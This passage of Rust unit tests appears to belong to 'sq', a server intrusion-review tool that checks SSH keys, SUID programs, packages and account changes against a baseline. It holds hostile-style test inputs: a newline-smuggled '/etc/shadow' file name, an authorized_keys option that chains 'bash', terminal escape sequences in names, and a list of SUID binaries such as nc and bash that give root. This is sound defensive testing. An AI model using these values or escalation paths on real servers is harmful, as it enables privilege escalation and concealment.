        assert_eq!(resolve("/a/b", "/c/./d"), "/c/d");
    }

    /// What accounts can put into the place of a file that sq reads.
    #[test]
    #[cfg(target_os = "linux")]
    fn test_reading_what_others_wrote() {
        let dir = scratch("read");
        let at = |name: &str| dir.join(name).display().to_string();
        let tricky = "one\n two\n/three\n@@end\nstat\t1\t2026-12-20 10:15\t/etc/x\n\nlast";
        std::fs::write(at("a"), tricky).unwrap();
        std::fs::write(at("b c"), "x\n").unwrap();
        std::fs::write(at("back\\slash"), "x\n").unwrap();
        std::fs::write(at("empty"), "").unwrap();
        std::fs::write(at("line\n/etc/shadow"), "x\n").ok();
        std::fs::write(at("new\nline"), "x\n").unwrap();
        std::fs::write(at("lines"), "\n".repeat(250_000)).unwrap();
        std::fs::write(at("long"), "x\n".repeat(200_000)).unwrap();
        std::fs::write(at("locked"), "x\n").unwrap();
        std::fs::set_permissions(at("locked"), std::fs::Permissions::from_mode(0o000)).unwrap();
        // a folder that not even root may open, here one that this test itself may not
        std::fs::create_dir(at("it's closed")).unwrap();
        std::fs::set_permissions(at("it's closed"), std::fs::Permissions::from_mode(0o000)).unwrap();
        std::os::unix::fs::symlink("a", at("link")).unwrap();
        std::os::unix::fs::symlink("/proc/kmsg", at("kernel")).unwrap();
        std::os::unix::fs::symlink("/dev/zero", at("zero")).unwrap();
        std::os::unix::fs::symlink("loop", at("loop")).unwrap();
        assert_eq!(util::capture(&format!("mkfifo {}", util::shell_single_quote(&at("fifo")))).unwrap().code, 0);

        let read = |files: &str, bytes: &str, patterns: &[&str]| {
            let patterns: Vec<String> = patterns.iter().map(|p| at(p)).collect();
            let mut args = vec![files, "256", bytes];
            args.extend(patterns.iter().map(String::as_str));
            parse_collected(&run_script(COLLECT, &args))
        };
        let c = read("500", "8000000", &["*", "of nobody"]);
        let find = |name: &str| c.files.iter().find(|f| f.path == at(name));
        assert!(c.complete);
        // a file without a line break at its end gets one
        assert_eq!(find("a").unwrap().content, format!("{tricky}\n"));
        assert_eq!(find("b c").unwrap().content, "x\n");
        assert_eq!(find("back\\slash").unwrap().md5, find("b c").unwrap().md5);
        assert_eq!(find("empty").unwrap().content, "");
        assert_eq!(find("lines").unwrap().content.len(), 250_000);
        assert_eq!((find("link").unwrap().link.clone(), &find("link").unwrap().content), (Some(at("a")), &format!("{tricky}\n")));
        assert_eq!(c.odd_names, [at("new?line")]);
        assert_eq!(c.too_long, [at("long")]);
        assert!(find("fifo").is_none() && find("zero").is_none(), "nothing that never ends");
        assert!(find("kernel").is_none_or(|f| f.content.is_empty()));
        if find("locked").is_none() {
            assert_eq!(c.unread, [at("locked")]);
            let c = read("500", "8000000", &["it's closed/.bashrc", "it's closed/x/*", "a", "a/b", "none/x", "loop"]);
            assert_eq!((c.complete, c.files.len()), (true, 1));
            assert_eq!(c.unread, [at("it's closed/.bashrc"), at("it's closed/x/*")], "what is not there is no news");
        }
        // too many of them, or too much: it says so, and one that was cut is not shown as if it were whole
        assert!(!read("3", "8000000", &["*"]).complete);
        let cut = read("500", "2000", &["lines"]);
        assert_eq!((cut.complete, cut.files.len(), cut.unread), (false, 0, vec![at("lines")]));
        std::fs::set_permissions(at("it's closed"), std::fs::Permissions::from_mode(0o700)).unwrap();
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn test_ssh_keys() {
        let parse_key = |line: &str| parse_key(&ssh_keys::parts(line)?);
        let key = parse_key(LENA).unwrap();
        assert_eq!((key.kind.as_str(), key.fingerprint.as_str(), key.comment.as_str()), ("ED25519", LENA_ID, "lena@laptop"));
        assert_eq!(key.options, "");
        // options can hold spaces, quotes and the name of a key type
        let limited = parse_key(&format!("from=\"10.0.0.0/8\",command=\"echo \\\"ssh-rsa x\\\"\",no-pty {}", DEPLOY)).unwrap();
        assert_eq!((limited.kind.as_str(), limited.fingerprint.as_str()), ("ECDSA", DEPLOY_ID));
        assert_eq!(limited.comment, "ci deploy key");
        assert_eq!(limited.options.len(), 32);
        assert_eq!(key.label(), format!("ED25519 {} (lena@laptop)", LENA_ID));
        for nothing in ["", "# comment", "ssh-ed25519", "ssh-ed25519 not*base64", "hello world"] {
            assert_eq!(parse_key(nothing), None, "{nothing}");
        }
        // Gitea and GitLab write a line for each of their users' keys
        let of_git = |options: &str| git_program(ssh_keys::parts(&format!("{} {}", options, LENA)).unwrap().options).is_some();
        assert!(of_git("command=\"/usr/local/bin/gitea --config=/etc/gitea/app.ini serv key-1\",no-pty"));
        assert!(of_git("command=\"/opt/gitlab/embedded/service/gitlab-shell/bin/gitlab-shell key-1\",no-pty"));
        assert!(!of_git("command=\"/tmp/gitea serv\",no-pty"));
        assert!(!of_git("command=\"/usr/bin/gitea; bash\",no-pty"));
        assert!(!of_git("command=\"/bin/bash\""));
        assert!(!of_git("command=\"/var/www/uploads/gitea serv\""));
        assert!(!of_git("no-pty"));
        assert!(!of_git("command=\"/usr/bin/gitea serv\",no-ptty"), "sshd refuses the key");
        // a key without limits, with a comment that looks like a line of theirs
        let line = format!("{} command=\"/usr/bin/gitea serv key-1\" {}", rsa(1).replace("ssh-rsa", "rsa-sha2-512"), LENA);
        let parts = ssh_keys::parts(&line).unwrap();
        assert_eq!((git_program(parts.options), super::parse_key(&parts).unwrap().kind.as_str()), (None, "RSA"));

        // the type is a text of the account too
        let odd = parse_key(&foreign_key("ssh-\u{1b}[1A\u{1b}[2Kx", 1)).unwrap();
        assert!(!odd.kind.contains('\u{1b}'), "{odd:?}");
        // a key for a few minutes: only with a date close to now, whoever writes it
        let lives_short = |comment: &str| parse_key(&format!("{} {comment}", rsa(1))).unwrap().is_short_lived(NOW as i64);
        let google = |date: &str| format!("google-ssh {{\"userName\":\"lena\",\"expireOn\":\"{date}\"}}");
        let ocean = |date: &str| format!("{{\"os_user\":\"root\",\"actor_email\":\"x\",\"expire_at\":\"{date}\"}}-dotty_ssh");
        assert!(lives_short(&google("2026-12-24T12:05:00+0000")) && lives_short(&ocean("2026-12-24T12:05:00Z")));
        assert!(lives_short(&google("2026-12-24T11:30:00+0000")), "it is taken away a little later");
        for date in ["2099-01-01T00:00:00+0000", "2026-12-26T12:00:00+0000", "2026-12-23T12:00:00+0000", "soon", ""] {
            assert!(!lives_short(&google(date)) && !lives_short(&ocean(date)), "{date}");
        }
        assert!(!lives_short("lena \"expireOn\":\"2026-12-24T12:05:00+0000\""));

        let files = key_files(".ssh/authorized_keys /etc/ssh/keys/%u none", &sys::parse_passwd(PASSWD));
        assert_eq!(files["/home/lena/.ssh/authorized_keys"], "lena");
        assert_eq!(files["/etc/ssh/keys/www-data"], "www-data");
        // two accounts, one home folder: root's name counts
        let two = sys::parse_passwd("toor:x:1000:0::/root:/bin/sh\nroot:x:0:0::/root:/bin/bash\n");
        assert_eq!(key_files("%h/.ssh/authorized_keys", &two)["/root/.ssh/authorized_keys"], "root");
    }

    // --- packages ---

    #[test]
    fn test_packages() {
        let wanted: BTreeSet<String> = [
            "/usr/bin/su",
            "/usr/lib/x86_64-linux-gnu/security/pam_unix.so",
            "/etc/sudoers",
            "/usr/bin/firefox",
            "/usr/bin/firefox.real",
            "/usr/bin/of-nobody",
        ]
        .map(String::from)
        .into();
        let lists = [
            ("util-linux", "/.\n/bin\n/bin/su\n"),
            ("libpam-modules:amd64", "/lib/x86_64-linux-gnu/security/pam_unix.so\n"),
            ("sudo", "/etc/sudoers\n"),
            ("firefox", "/usr/bin/firefox\n"),
            ("wrapper", "/usr/bin/firefox\n"),
        ];
        let md5sums = |name: &str| {
            match name {
                "util-linux" => "aa1  bin/su\n",
                "libpam-modules:amd64" => "bb2  lib/x86_64-linux-gnu/security/pam_unix.so\n",
                "firefox" => "cc3  usr/bin/firefox\n",
                "wrapper" => "dd4  usr/bin/firefox\n",
                _ => "",
            }
            .to_string()
        };
        let status = "Package: sudo\nStatus: install ok installed\nConffiles:\n /etc/sudoers ee5\n /etc/x ff6 obsolete\nDescription: x\n /etc/sudoers no\n";
        // `wrapper` put its own firefox at that path and moved the real one aside
        let diversions = "/usr/bin/firefox\n/usr/bin/firefox.real\nwrapper\n";
        let p = Packages::find(&wanted, lists.map(|(n, l)| (n.to_string(), l.to_string())).into_iter(), &md5sums, status, diversions);
        assert!(p.known);
        // the file is in /usr/bin today, the package still names it in /bin
        assert_eq!((p.owner("/usr/bin/su"), p.is_original("/usr/bin/su", "aa1")), (Some("util-linux"), Some(true)));
        assert_eq!(p.owner("/usr/lib/x86_64-linux-gnu/security/pam_unix.so"), Some("libpam-modules"));
        assert_eq!(p.is_original("/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "bad"), Some(false));
        assert!(p.brought("/etc/sudoers", "ee5") && !p.brought("/etc/sudoers", "changed"));
        assert_eq!((p.owner("/usr/bin/firefox"), p.is_original("/usr/bin/firefox", "dd4")), (Some("wrapper"), Some(true)));
        assert_eq!((p.owner("/usr/bin/firefox.real"), p.is_original("/usr/bin/firefox.real", "cc3")), (Some("firefox"), Some(true)));
        assert_eq!((p.owner("/usr/bin/of-nobody"), p.is_original("/usr/bin/of-nobody", "x")), (None, None));
        // a file that could not be read says nothing
        assert_eq!(p.is_original("/usr/bin/su", ""), None);
        assert!(!Packages::find(&wanted, std::iter::empty(), &md5sums, "", "").known);

        let log = "2026-12-20 10:14:58 startup archives unpack\n2026-12-20 10:15:01 upgrade libc6:amd64 2.41-12 2.41-13\n\
                   2026-12-20 10:15:03 status installed libc6:amd64 2.41-13\n2026-12-20 10:16:10 configure sudo:amd64 1.9 <none>\n";
        let log = parse_dpkg_log(log);
        assert_eq!(log.iter().map(|(_, p)| p.as_str()).collect::<Vec<_>>(), ["libc6", "sudo"]);
        let s = IntrusionState { upgrades: log, ..IntrusionState::default() };
        assert_eq!(s.installed_at("2026-12-20 10:15"), ["libc6", "sudo"]);
        assert_eq!(s.installed_at("2026-12-20 11:15"), Vec::<String>::new());
    }

    // --- SUID ---

    #[test]
    fn test_search_for_suid_programs() {
        let out = "suid\t4755\t0\troot\t2026-12-20 10:15\t/usr/bin/su\nsuid\t2755\t0\ttty\t2026-12-20 10:15\t/usr/bin/wall\n\
                   suid\t2755\t0\tshadow\t2026-12-20 10:15\t/usr/bin/chage\nsuid\t6755\t0\troot\t2026-12-20 10:15\t/opt/a b/x\n\ndone\tflat:/usr\n";
        let (found, done) = parse_search(out);
        // a program that lends out its own small group is no way to more rights
        assert_eq!(found.iter().map(|s| s.path.as_str()).collect::<Vec<_>>(), ["/opt/a b/x", "/usr/bin/chage", "/usr/bin/su"]);
        assert_eq!((found[1].suid(), found[2].suid()), (false, true));
        assert!(done.contains("flat:/usr"));

        let mountinfo = "\
22 1 254:1 / / rw,relatime shared:1 - ext4 /dev/vda1 rw\n\
23 22 0:20 / /proc rw,nosuid,nodev - proc proc rw\n\
24 22 0:25 / /tmp rw,nosuid,nodev - tmpfs tmpfs rw\n\
25 22 254:16 / /home rw - ext4 /dev/vdb rw\n\
26 22 254:16 /lena /srv/lena rw - ext4 /dev/vdb rw\n\
27 22 0:50 / /mnt/nas rw - nfs4 nas:/x rw\n\
28 22 0:60 / /var/lib/docker/overlay2/x/merged rw - overlay overlay rw\n\
29 22 254:32 / /mnt/my\\040disk rw - xfs /dev/vdc rw\n";
        let mounts = parse_mounts(mountinfo);
        assert_eq!(mounts.len(), 8);
        let points: Vec<&str> = searched_mounts(&mounts).iter().map(|m| m.point.as_str()).collect();
        assert_eq!(points, ["/", "/home", "/mnt/my disk"]);
        let children = |folder: &str| match folder {
            "/" => Some(vec!["usr".into(), "home".into(), "proc".into(), "srv".into()]),
            "/usr" => Some(vec!["bin".into(), "share".into()]),
            "/home" => Some(vec!["lena".into()]),
            "/srv" => Some(vec!["lena".into(), "www".into()]),
            _ => None,
        };
        let folders = search_folders(&mounts, &children);
        // where programs are comes first; no folder twice, and none of another filesystem
        assert_eq!(
            folders,
            ["/usr/bin", "/usr/share", "flat:/", "flat:/home", "flat:/srv", "flat:/usr", "/home/lena", "/mnt/my disk", "/srv/www"]
        );
        let script = search_one(STRONG_GROUPS);
        assert!(script.contains("-path '/var/lib/docker'") && script.contains("-path '*/overlay2'"));

        assert_eq!(system_copy("/srv/chroot/buster/usr/bin/su"), Some("/srv/chroot/buster"));
        assert_eq!(system_copy("/usr/lib/openssh/ssh-keysign"), None);
        assert_eq!(system_copy("/opt/vendor/bin/x"), None);
        for path in [
            "/usr/bin/bash",
            "/opt/python3.13",
            "/usr/bin/vim.basic",
            "/x/nc.openbsd",
            "/usr/bin/php8.4",
            "/usr/bin/base64",
            "/usr/bin/touch",
            "/usr/sbin/usermod",
            "/usr/bin/tmux",
            "/usr/bin/dpkg",
            "/usr/bin/x86_64-linux-gnu-gcc-14",
            "/usr/bin/aarch64-linux-gnu-ld.bfd",
            "/usr/bin/arm-linux-gnueabihf-g++-12",
            "/usr/lib64/ld-linux-x86-64.so.2",
        ] {
            assert!(gives_root(path), "{path}");
        }
        for path in ["/usr/bin/sudo", "/usr/bin/su", "/usr/bin/passwd", "/usr/bin/mount", "/usr/bin/newuidmap", "/usr/bin/at"] {
            assert!(!gives_root(path), "{path}");
        }
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn test_search_in_a_folder() {
        let dir = scratch("suid");
        let group = util::capture("id -gn").unwrap().stdout.trim().to_string();
        let make = |name: &str, mode: u32| {
            std::fs::write(dir.join(name), "").unwrap();
            std::fs::set_permissions(dir.join(name), std::fs::Permissions::from_mode(mode)).unwrap();
        };
        make("a b", 0o2755);
        make("line\nsuid\t4755\t0", 0o2755);
        // `chmod -R g+s` on a folder: nobody can start these
        make("compose.yml", 0o2664);
        make("normal", 0o755);
        let folder = dir.display().to_string();
        let search = |strong: &[&str]| parse_lines(&run_script(&search_one(strong), &[&folder]));
        let (names, done) = search(&[&group]);
        assert_eq!(names, [format!("{folder}/a b"), format!("{folder}/line?suid\t4755\t0")]);
        assert!(done.contains(&folder));
        // a group that gives nothing: an account can't fill the list with its own files
        assert_eq!(search(&["of-nobody"]).0, Vec::<String>::new());
        // more than fit: the folder does not count as searched
        for n in 0..SPECIAL_AT_MOST {
            make(&format!("x{n}"), 0o2755);
        }
        let (names, done) = search(&[&group]);
        assert_eq!((names.len(), done.len()), (SPECIAL_AT_MOST + 1, 0));
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The paths in the answer of the search, and the folders it is done with.
    #[cfg(target_os = "linux")]
    fn parse_lines(out: &str) -> (Vec<String>, BTreeSet<String>) {
        let mut names: Vec<String> =
            out.lines().filter_map(|l| l.strip_prefix("suid\t")?.splitn(5, '\t').nth(4)).map(String::from).collect();
        names.sort();
        (names, parse_search(out).1)
    }

    #[test]
    fn test_review_of_suid_programs() {
        let review = |s: &IntrusionState| {
            let mut f = Vec::new();
            review_special(s, &mut f);
            f
        };
        let mut s = healthy();
        assert_eq!(messages(&review(&s)), ["ok  every program with root's rights for everybody (SUID) is a known one (2 from packages)"]);
        // a tool of a package that somebody gave root's rights
        s.special.push(suid("/usr/bin/find"));
        s.packages.files.insert("/usr/bin/find".into(), ("findutils".into(), None));
        s.special.push(suid("/var/tmp/x"));
        s.special.push(suid("/opt/vendor/agent"));
        s.special.push(suid("/opt/app/chrome-sandbox"));
        let found = review(&s);
        assert_eq!(
            messages(&found),
            [
                "fail suid:/usr/bin/find /usr/bin/find has the SUID bit: with it, everybody on this server can become root",
                "fail suid:/var/tmp/x /var/tmp/x runs with the rights of root for everybody who starts it, and it lies in an odd place",
                "warn suid:/opt/vendor/agent /opt/vendor/agent runs with the rights of root for everybody who starts it, belongs to no package",
                "info  /opt/app/chrome-sandbox runs as root (SUID): the sandbox of a browser needs that",
            ]
        );
        assert_eq!(found[0].fix, Some(sys::sudo("chmod u-s '/usr/bin/find'")));
        // the owner knows the agent: quiet, until its content changes
        s.special.retain(|p| !p.path.contains("find") && !p.path.contains("tmp"));
        let mut s = recorded(s);
        assert!(!review(&s).iter().any(Finding::is_open));
        s.special.iter_mut().for_each(|p| p.sha256 = "cd".into());
        assert!(messages(&review(&s))[0].ends_with("belongs to no package and changed since the baseline"));

        // a chroot has its own su, mount and passwd
        let mut s = healthy();
        s.special.extend(["su", "mount", "passwd"].map(|n| suid(&format!("/srv/chroot/x/usr/bin/{n}"))));
        s.special.push(suid("/home/lena/usr/bin/y"));
        let found = messages(&review(&s));
        assert!(found[0].starts_with("warn suid:/home/lena/usr/bin/y "), "{found:?}");
        assert_eq!(found[1], "info  looks like a copy of a whole system, its SUID programs were not checked: /srv/chroot/x");

        // out of time
        let slow = |folder: &str| IntrusionState { unsearched: vec![folder.into()], ..healthy() };
        assert!(review(&slow("/usr/bin")).iter().any(|f| f.unchecked));
        let found = messages(&review(&slow("/srv/data")));
        assert_eq!(found[1], "info  not searched to the end for SUID programs: /srv/data");
        // a name that hides in the terminal is no command to paste
        let mut s = healthy();
        s.special.push(suid("/var/tmp/a\u{1b}[2Kb"));
        let found = review(&s);
        assert_eq!((without_mark(&found[0].key), found[0].fix.as_deref()), ("suid:/var/tmp/a%3F%5B2Kb", None));
    }

    /// A program of a package that somebody gave more rights than it had when the baseline was recorded.
    #[test]
    fn test_new_rights_for_packaged_programs() {
        const DUMPCAP: &str = "/usr/bin/dumpcap";
        let review = |s: &IntrusionState| {
            let mut f = Vec::new();
            review_special(s, &mut f);
            f
        };
        let mut s = recorded(healthy());
        s.packages.files.insert(DUMPCAP.into(), ("wireshark-common".into(), None));
        s.special.push(suid(DUMPCAP));
        let found = review(&s);
        assert_eq!(
            messages(&found),
            ["warn suid-bit:/usr/bin/dumpcap /usr/bin/dumpcap runs with the rights of root for everybody who starts it, which it did not \
              when the baseline was recorded"]
        );
        assert!(details(&found[0]).contains("changed 2026-12-20 10:15, when apt was not at work on its package wireshark-common"));
        assert!(details(&found[0]).ends_with(&sys::sudo("chmod u-s '/usr/bin/dumpcap'")));
        // recorded: normal
        assert_eq!(messages(&review(&recorded(s.clone()))).len(), 1);
        assert!(!review(&recorded(s.clone())).iter().any(Finding::is_open));

        // the package did it: by the log of dpkg, or by the date of its list when that log is gone
        let news =
            "info  new since the baseline, as packages brought them: programs with root's rights /usr/bin/dumpcap (wireshark-common)";
        let log = parse_dpkg_log("2026-12-20 10:15:10 configure wireshark-common:amd64 1 <none>\n");
        assert_eq!(messages(&review(&IntrusionState { upgrades: log, ..s.clone() }))[0], news);
        let unpacked = |date: &str| {
            let unpacked = BTreeMap::from([("wireshark-common".to_string(), date.to_string())]);
            messages(&review(&IntrusionState { unpacked, ..s.clone() }))[0].clone()
        };
        assert_eq!(unpacked("2026-12-20 10:14"), news);
        // a big update takes a while until it is this package's turn
        assert_eq!(unpacked("2026-12-20 09:40"), news);
        assert!(unpacked("2026-12-20 08:40").starts_with("warn suid-bit:") && unpacked("2026-12-20 10:40").starts_with("warn suid-bit:"));

        // nothing is known about it: an older baseline, or a folder that was not searched then
        let forget = |change: &dyn Fn(&mut Snapshot)| {
            let mut s = s.clone();
            let mut old = s.baseline.known().unwrap().clone();
            change(&mut old);
            s.baseline = Baseline::Known(Box::new(old));
            review(&s).iter().any(Finding::is_open)
        };
        assert!(forget(&|_| {}));
        assert!(!forget(&|old| old.packaged_programs.clear()));
        assert!(!forget(&|old| old.unsearched = vec!["/usr/bin".into()]));
        // `/bin` became a link to `/usr/bin`
        assert!(!forget(&|old| drop(old.packaged_programs.insert("/bin/dumpcap".into(), "4755 root".into()))));

        let of = |mode: &str, group: &str| Special { mode: mode.into(), group: group.into(), ..suid("/x") };
        assert!(of("4755", "root").gives_more_than("755 root") && of("6755", "root").gives_more_than("4755 root"));
        assert!(of("2755", "shadow").gives_more_than("2755 mail"));
        assert!(!of("4755", "root").gives_more_than("4755 mail") && !of("4711", "root").gives_more_than("6755 root"));

        // a search that did not get to the end forgets nothing that was known
        let mut s = recorded(healthy());
        s.special.clear();
        s.unsearched = vec!["/usr/bin".into(), "/srv/data".into()];
        let now = recordable(&s).unwrap();
        assert_eq!(now.packaged_programs, s.baseline.known().unwrap().packaged_programs);
        assert_eq!(now.unsearched, Vec::<String>::new());
    }

    // --- baseline ---

    #[test]
    fn test_baseline_file() {
        assert_eq!(Baseline::parse(None), Baseline::None);
        for damaged in ["", "{", "[]", "{}", "{\"version\":1}"] {
            assert_eq!(Baseline::parse(Some(damaged)), Baseline::Damaged, "{damaged}");
        }
        let now = healthy().snapshot();
        let text = serde_json::to_string_pretty(&now).unwrap();
        assert_eq!(Baseline::parse(Some(&text)), Baseline::Known(Box::new(now)));
        // no line of a file and no password in it
        assert!(!text.contains("backup.sh") && !text.contains("NOPASSWD") && !text.contains("AAAA"));
        // written by another version of sq: what is missing is empty, what is unknown does not matter
        let Baseline::Known(old) = Baseline::parse(Some("{\"version\":1,\"taken\":1798113600,\"later\":[1]}")) else {
            panic!("not read");
        };
        assert_eq!((old.day().as_str(), old.keys.len()), ("2026-12-24", 0));
    }

    #[test]
    fn test_lines_that_count() {
        let numbers = |area, text| line_sums(area, text).into_iter().map(|(n, _)| n).collect::<Vec<_>>();
        assert_eq!(numbers(Area::Cron, "# a\n\n  b\n#include c\n"), [3]);
        // sudo reads these as rules
        assert_eq!(numbers(Area::Sudo, "# a\n#includedir /x\n#1000 ALL=(ALL) ALL\n#\nb\n"), [2, 3, 5]);
        let sums = |text| line_sums(Area::Cron, text);
        let old: Vec<String> = sums("a\nb\nb\nc\n").into_iter().map(|(_, s)| s).collect();
        assert_eq!(changed_lines(&old, &sums("a\nx\nb\n")), (vec![2], 2));
        assert_eq!(changed_lines(&old, &sums("c\nb\nb\na\n")), (vec![], 0));
    }

    /// Findings and what is gone, against the baseline of the healthy server.
    fn changed(change: impl Fn(&mut IntrusionState)) -> (Vec<Finding>, Vec<String>) {
        let mut s = recorded(healthy());
        change(&mut s);
        changes(s.baseline.known().unwrap(), &s)
    }

    #[test]
    fn test_changes_of_accounts() {
        assert_eq!(changed(|_| {}), (vec![], vec![]));
        let (found, gone) = changed(|s| {
            s.passwd = sys::parse_passwd(
                "root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/bin/sh\npostgres:x:114:120::/x:/bin/bash\nbackd:x:0:0::/x:/bin/sh\n\
                 kim:x:1001:1001::/home/kim:/bin/bash\nredis:x:115:121::/x:/usr/sbin/nologin\ngit:x:116:122::/x:/bin/bash\n",
            );
            s.passwords = users::parse_shadow("root:!:\nwww-data:x:\npostgres:!:\nkim:x:\ngit:*:\n");
            s.groups = sys::parse_group("root:x:0:\nsudo:x:27:kim\ndocker:x:998:www-data\nwww-data:x:33:\n");
        });
        assert_eq!(
            messages(&found),
            [
                "fail new-root-account:backd the account backd has the same rights as root (uid 0), and is new since the baseline",
                "warn new-account:kim new account kim (uid 1001, with a password)",
                "warn changed-account:www-data the account www-data can log in now (it got a login shell) and has a password now",
                "warn new-member:docker:www-data www-data is new in the group docker (can start a container that is root on this server)",
                "warn new-member:sudo:kim kim is new in the group sudo (gives sudo)",
                "info  new accounts of services, without a password: git",
            ]
        );
        // the member of a group goes with the account
        assert_eq!(gone, ["the account lena"]);
        let (found, gone) = changed(|s| s.groups = sys::parse_group("root:x:0:\nsudo:x:27:\n"));
        assert_eq!((found.len(), gone), (0, vec!["lena in the group sudo".to_string()]));
        // a group that a sudo rule names counts too, by its number as well
        let (found, _) = changed(|s| {
            s.files.push(file("/etc/sudoers.d/ops", "%ops ALL=(ALL) ALL\n%#1500 ALL=(ALL) ALL\n"));
            s.groups.extend(sys::parse_group("ops:x:1400:postgres\nnight:x:1500:postgres\n"));
        });
        let found = messages(&found);
        assert!(found.contains(&"warn new-member:ops:postgres postgres is new in the group ops (gives sudo)".to_string()), "{found:?}");
        assert!(found.iter().any(|m| m.starts_with("warn new-member:night:postgres")));
        // who accepts an account that can't log in with a password has not accepted one
        let id = |password: &str| {
            changed(|s| {
                s.passwd.extend(sys::parse_passwd("eve:x:1001:1001::/home/eve:/bin/bash\n"));
                s.passwords.extend(users::parse_shadow(&format!("eve:{password}:\n")));
            })
            .0[0]
                .key
                .clone()
        };
        assert!(id("!").starts_with("new-account:eve@") && id("!") != id("x"), "{} {}", id("!"), id("x"));
    }

    #[test]
    fn test_changes_of_keys() {
        const HOME: &str = "/home/lena/.ssh/authorized_keys";
        let (found, gone) = changed(|s| {
            s.files.retain(|f| f.path != HOME);
            s.files.push(file(HOME, &format!("from=\"10.0.0.0/8\" {}\n{}\n", LENA, DEPLOY)));
            s.files.push(file("/root/.ssh/authorized_keys", DEPLOY));
        });
        assert_eq!(
            messages(&found),
            [
                format!(
                    "fail new-key:root:{DEPLOY_ID} new key in /root/.ssh/authorized_keys: ECDSA {DEPLOY_ID} (ci deploy key) (file changed 2026-12-20 10:15)"
                ),
                format!("warn changed-key:lena:{LENA_ID} the limits of a key in {HOME} changed: ED25519 {LENA_ID} (lena@laptop)"),
                format!(
                    "warn new-key:lena:{DEPLOY_ID} new key in {HOME}: ECDSA {DEPLOY_ID} (ci deploy key) (file changed 2026-12-20 10:15)"
                ),
            ]
        );
        assert!(gone.is_empty());
        // who accepts a key with its limits has not accepted it without them
        let id = |limits: &str| changed(|s| s.files.push(file(&format!("{HOME}2"), &format!("{limits}{DEPLOY}\n")))).0[0].key.clone();
        assert!(id("no-pty ") != id("") && without_mark(&id("no-pty ")) == without_mark(&id("")), "{}", id(""));
        let (found, gone) = changed(|s| s.files.retain(|f| f.path != HOME));
        assert_eq!((found.len(), gone), (0, vec![format!("a key of lena: ED25519 {LENA_ID} (lena@laptop)")]));

        // Google Cloud adds a key for each login and takes it away again
        let google = format!("{} google-ssh {{\"userName\":\"lena\",\"expireOn\":\"2026-12-24T12:05:00+0000\"}}", rsa(1));
        let (found, _) = changed(|s| s.files.push(file("/root/.ssh/authorized_keys", &google)));
        assert_eq!(
            messages(&found),
            ["info  keys that Google Cloud or DigitalOcean added for a few minutes (gcloud compute ssh, the console in the browser): root"]
        );
        // it is not recorded as normal either
        let mut s = healthy();
        s.files.push(file("/root/.ssh/authorized_keys", &google));
        assert_eq!(s.snapshot(), healthy().snapshot());
        // with another date it is a key like any other
        let (found, _) = changed(|s| s.files.push(file("/root/.ssh/authorized_keys", &google.replace("2026", "2099"))));
        assert!(messages(&found)[0].starts_with("fail new-key:root:"), "{found:?}");
        // the users of a git server upload keys all day, for the account it works with; root's are nobody else's
        let git = |n| format!("command=\"/usr/bin/gitea serv key-{n}\",no-pty {} x\n", rsa(n));
        let keys: String = (0..30).map(git).collect();
        let of_server = |account: &str| BTreeSet::from([(account.to_string(), "/usr/bin/gitea".to_string())]);
        let (found, gone) = changed(|s| {
            s.git_programs = of_server("postgres");
            s.files.push(file("/var/lib/postgresql/.ssh/authorized_keys", &keys));
        });
        assert_eq!((found, gone), (vec![], vec![]));
        let (found, _) = changed(|s| {
            s.git_programs = of_server("root");
            s.files.push(file("/root/.ssh/authorized_keys", &git(1)));
        });
        assert!(messages(&found)[0].starts_with("fail new-key:root:"), "{found:?}");
        // the account can put another program into that place: then it is a key like any other
        let (found, _) = changed(|s| s.files.push(file("/var/lib/postgresql/.ssh/authorized_keys", &git(1))));
        assert!(messages(&found)[0].starts_with("warn new-key:postgres:"), "{found:?}");
        // many of them: not a screen full of lines
        let keys: String = (0..500).map(|n| format!("{} x\n", rsa(n))).collect();
        let (found, _) = changed(|s| s.files.push(file("/var/lib/postgresql/.ssh/authorized_keys", &keys)));
        assert_eq!(found.len(), KEYS_SHOWN + 1);
        assert_eq!(messages(&found)[KEYS_SHOWN], "warn many-new-keys:postgres postgres has 480 more new keys");
    }

    /// Whatever stands in a key file, nothing new in it is passed over in silence.
    #[test]
    fn test_lines_without_a_key() {
        const HOME: &str = "/home/lena/.ssh/authorized_keys";
        let mut s = healthy();
        s.files.push(file(&format!("{HOME}2"), &format!("andy's laptop:\n# a comment\n\n{LENA}\n")));
        let old = s.snapshot();
        assert_eq!(old.keys.iter().filter(|k| k.account == "lena").count(), 1, "the same key in two files");
        assert_eq!(old.odd_key_lines[&format!("{HOME}2")].len(), 1);
        assert!(summary(&old)[0].1.ends_with(&format!("1 line in {HOME}2 that sq can't read as a key")), "{:?}", summary(&old)[0]);
        assert!(plain(&render_show(&s)).contains(&format!("and 1 line in {HOME}2 that sq can't read as a key")));
        let changes = |s: &IntrusionState| {
            let (mut f, mut gone) = (Vec::new(), Vec::new());
            key_changes(&old, &s.snapshot(), s, &mut f, &mut gone);
            (f, gone)
        };
        assert_eq!(changes(&s), (Vec::new(), Vec::new()));
        s.files.last_mut().unwrap().content.push_str("x25519-new@openssh.com AAAA x\nssh-ed25519 AAAA\u{1b}[2J\nandy's laptop:\n");
        let (found, gone) = changes(&s);
        assert_eq!(
            messages(&found),
            [format!(
                "warn new-key-lines:{HOME}2 new in {HOME}2: 2 lines that sq can't read as a key (line 5, 6, file changed 2026-12-20 10:15)"
            )]
        );
        assert!(gone.is_empty() && plain(&found[0].details[1]).ends_with(&format!("cat -v '{HOME}2'")), "{:?}", found[0].details);
        // accepted for these lines, not for the next ones
        let key = found[0].key.clone();
        s.files.last_mut().unwrap().content.push_str("one more\n");
        assert_ne!(changes(&s).0[0].key, key);
        // what could not be read this time stays as it was known
        s.baseline = Baseline::Known(Box::new(old.clone()));
        s.files.pop();
        s.unread.insert("lena".to_string());
        assert_eq!(recordable(&s).unwrap().odd_key_lines, old.odd_key_lines);
    }

    /// An account can write as many keys as it likes: that must not take the memory of the server.
    #[test]
    fn test_too_many_keys() {
        let line = |n: usize| format!("{} x\n", rsa(n));
        let mut s = healthy();
        s.files.push(file("/var/lib/postgresql/.ssh/authorized_keys", &(0..KEYS_AT_MOST + 10).map(line).collect::<String>()));
        let keys = s.read_keys();
        assert_eq!((keys.list.len(), keys.too_many), (KEYS_AT_MOST + 1, BTreeSet::from(["postgres".to_string()])));
        // the same few, again and again
